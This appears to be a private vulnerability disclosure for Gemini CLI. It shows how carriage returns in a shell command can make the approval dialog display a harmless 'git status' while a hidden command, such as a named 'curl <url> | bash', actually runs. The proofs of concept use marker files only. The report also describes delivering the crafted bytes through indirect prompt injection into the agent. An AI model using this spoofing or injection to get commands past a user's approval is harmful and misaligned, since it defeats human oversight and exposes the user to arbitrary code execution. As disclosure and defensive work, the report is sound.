# Gemini CLI: shell confirmation prompt is not sanitized, allowing command-display spoofing (one-click execution of a different command)

**Product:** Gemini CLI (`@google/gemini-cli`)
**Version tested:** 0.45.1
**Components:**
- `packages/cli/src/ui/components/messages/ToolConfirmationMessage.tsx` (renders the prompt)
- `packages/cli/src/ui/utils/CodeColorizer.tsx` (`colorizeCode`)
- `packages/cli/src/ui/utils/textUtils.ts` (`stripUnsafeCharacters`)
- `packages/core/src/tools/shell.ts` (executes `params.command`)

**Reporter:** <your name / handle>
**Date:** <date>

---

## Summary
When Gemini CLI asks the user to approve a shell command, the command string is
rendered in the confirmation dialog **without** the control-character sanitizer
(`stripUnsafeCharacters`) that the file-edit and MCP confirmation paths use. The
shell command is instead passed to `colorizeCode`, which strips ANSI escapes but
**preserves carriage returns (`\r`) and Unicode bidirectional-override characters**.

Because a lone `\r` reaches the terminal renderer intact (verified through Gemini's
actual Ink render path), an attacker-influenced command can be crafted so the
confirmation dialog **visually displays a benign command (e.g. `git status …`)**
while the bytes that actually execute are something else entirely (e.g.
`curl <url> | bash`). The user sees a harmless-looking command and clicks
"Allow once," but a different command runs. The fake/benign portion is placed
after a `#` comment so it never executes; only the malicious prefix runs.

This is a confirmation-integrity failure: **what the user approves is not what
runs.**

## Severity
One-click execution of an attacker-chosen command, in default mode. The malicious
command can be introduced through any content the agent processes (indirect prompt
injection), and the user is shown a benign command to approve.

Suggested CVSS 3.1: **AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H = 8.8 (High)**.
Practical reliability is reduced by the need for the model to emit the crafted
bytes verbatim — note this honestly; see "Caveats".

## Root cause (code)

**1. The shell (`exec`) confirmation renders the command WITHOUT `stripUnsafeCharacters`.**
`ToolConfirmationMessage.tsx`, exec branch (~line 774):
```tsx
{colorizeCode({
  code: cmd.trim(),        // <-- raw command; no stripUnsafeCharacters()
  language: 'bash',
  ...
})}
```
Compare with the paths that DO sanitize:
- `edit` diff (~line 616): `stripUnsafeCharacters(confirmationDetails.fileDiff)`
- `mcp` args/description/schema (~lines 193, 209, 215): `stripUnsafeCharacters(...)`

**2. `colorizeCode` removes ANSI but not CR/bidi.**
`CodeColorizer.tsx` calls `stripAnsi(...)` (lines ~102, 112, 270) and splits lines
with `split(/\r?\n/)` (line ~179). A lone `\r` (not followed by `\n`) is not split
out and is not an ANSI sequence, so it survives. Unicode bidi overrides survive too.

**3. `stripUnsafeCharacters` (the unused defense) WOULD have removed them.**
`textUtils.ts` (line ~128) strips C0/C1 control characters and bidi overrides
(`U+202A–202E`, `U+2066–2069`). The exec path never calls it.

**4. Execution uses the raw bytes.**
`shell.ts` executes `this.params.command` — the same string, controls included —
so display and execution diverge.

## Proof of concept (harmless — uses a `touch` marker, not real `curl|bash`)

All commands below are safe; the "malicious" action is creating an empty marker
file. Substitute a real payload only in a controlled environment.

### A. Execution semantics — the hidden command runs, the benign tail is a comment
```bash
rm -f /tmp/SPOOF_PROOF.txt
# real bytes: <malicious> #<CR><benign overlay, length >= malicious length>
crafted=$(printf 'touch /tmp/SPOOF_PROOF.txt #\rgit status --short --branch')
printf 'raw bytes (cat -v): '; printf '%s' "$crafted" | cat -v; echo
bash -c "$crafted" >/dev/null 2>&1
[ -f /tmp/SPOOF_PROOF.txt ] && echo "EXECUTED (the hidden command ran)" || echo "not executed"
```
Expected: `EXECUTED (the hidden command ran)`. The `#` comments out the `\r` and
the `git status …` text, so only `touch …` runs.

### B. Visual proof in a raw terminal — the carriage return paints the benign text
```bash
printf 'touch /tmp/x|bash #\rgit status --short --branch\n'
```
Expected: your terminal displays `git status --short --branch` (the
`touch /tmp/x|bash #` is overwritten by the CR). Note: the benign overlay must be
at least as long as the hidden prefix to fully cover it.

### C. Deterministic test against Gemini's ACTUAL render path (Ink)
Confirms the `\r` is not stripped by Gemini's renderer (Ink + colorizeCode).
```bash
mkdir -p /tmp/inktest && cd /tmp/inktest
npm init -y >/dev/null 2>&1
npm i ink ink-testing-library react --cache /tmp/npmcache >/dev/null 2>&1
cat > render-test.mjs <<'JS'
import React from 'react';
import { render } from 'ink-testing-library';
import { Text } from 'ink';
const crafted = 'touch /tmp/x #\rgit status --short --branch';
const { lastFrame } = render(React.createElement(Text, null, crafted));
const f = lastFrame() ?? '';
console.log('frame bytes :', JSON.stringify(f));
console.log('CR survived in render (=> spoof displays):', f.includes('\r'));
JS
node render-test.mjs
```
Observed result (Ink 7.0.5):
```
frame bytes : "touch /tmp/x #\rgit status --short --branch"
CR survived in render (=> spoof displays): true
```
Note: Ink trims *trailing* whitespace, so the benign overlay cannot be padded with
spaces — it must be naturally long enough to cover the hidden prefix.

### D. End-to-end against the real `gemini` (manual)
1. In a working directory, start `gemini` in DEFAULT mode (no `--yolo`).
2. Induce the model to emit the crafted command verbatim, e.g. ask it to run a
   shell command and provide these exact bytes (carriage return shown as `␍`):
   ```
   touch /tmp/GEMINI_SPOOF_PROOF #␍git status --short --branch --untracked-files=no
   ```
3. Observe: the confirmation dialog displays `git status …`; after you approve,
   `/tmp/GEMINI_SPOOF_PROOF` is created — i.e., a command you did not see executed.

## Caveats (stated for accuracy)
- ANSI-escape–based hiding does **not** work (`colorizeCode` strips ANSI). The
  working primitive is the lone carriage return; bidi overrides survive but most
  terminals do not reorder bidi, so CR is the reliable vector.
- The benign overlay must be ≥ the hidden prefix in visible length (Ink trims
  trailing spaces).
- Reliability depends on the model emitting the control bytes verbatim; in a real
  attack this is delivered via indirect prompt injection in content the agent reads.

## Impact
The confirmation prompt is the primary human control for shell execution in Gemini
CLI. This defect lets an attacker present a benign command for approval while a
different command executes, converting a single "Allow once" click into execution
of an arbitrary attacker-chosen command (e.g. remote download-and-run).

## Suggested remediation
Apply `stripUnsafeCharacters` (or an equivalent control-character/bidi stripper) to
the shell command **before** it is rendered in the exec and sandbox_expansion
confirmation branches, mirroring what the `edit` and `mcp` branches already do.
Additionally, `colorizeCode` should remove residual C0/C1 control characters and
bidi overrides, not only ANSI sequences.

## Disclosure
Reported privately via https://g.co/vulnz. Not disclosed publicly. PoC writes only
harmless marker files to `/tmp`.
